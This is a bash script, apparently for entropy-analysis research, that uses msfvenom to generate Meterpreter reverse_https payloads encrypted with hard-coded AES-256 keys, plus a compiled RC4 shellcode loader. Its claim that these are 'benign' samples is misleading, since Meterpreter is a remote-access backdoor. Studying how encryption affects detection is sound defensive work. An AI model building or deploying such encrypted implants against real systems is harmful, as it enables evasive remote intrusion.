#!/bin/bash

set -e

echo "[*] Generating 5 benign binary samples for entropy analysis..."

# 1. Baseline: unencoded, unencrypted x64 ELF binary 
echo "[+] Building 01_baseline_exec.elf..."
msfvenom -p linux/x64/exec CMD='echo "hello"' -f elf -o 01_baseline_exec.elf

# 2. Staged PE: compact AES-256 encrypted stager inside a Windows PE template (high container dilution)
echo "[+] Building 02_aes256_staged.exe..."
msfvenom -p windows/meterpreter/reverse_https --encrypt aes256 --encrypt-key 8115c0b7e4b5442dcb58a55ddbf7d432 -f exe -o 02_aes256_staged.exe

# 3. Stageless PE: large AES-256 payload wrapped in a Windows PE template (moderate container dilution)
echo "[+] Building 03_aes256_stageless.exe..."
msfvenom -p windows/x64/meterpreter_reverse_https --encrypt aes256 --encrypt-key 807f2e644b964e518fda215cb6c76b8e -f exe -o 03_aes256_stageless.exe

# 4. Pure Ciphertext (Raw): same AES-256 stageless payload without container overhead (very high global & local)
echo "[+] Building 04_aes256_stageless_raw.bin..."
msfvenom -p windows/x64/meterpreter_reverse_https --encrypt aes256 --encrypt-key 807f2e644b964e518fda215cb6c76b8e --encrypt-iv 1234567890abcdef -f raw -o 04_aes256_stageless_raw.bin

# 5. Custom C Loader: minimal RC4-encrypted shellcode inside a compiled ELF with executable stack
echo "[+] Compiling 05_rc4_custom_loader.elf..."
gcc -z execstack -o 05_rc4_custom_loader.elf 05_rc4_custom_loader.c

echo "[*] Done."
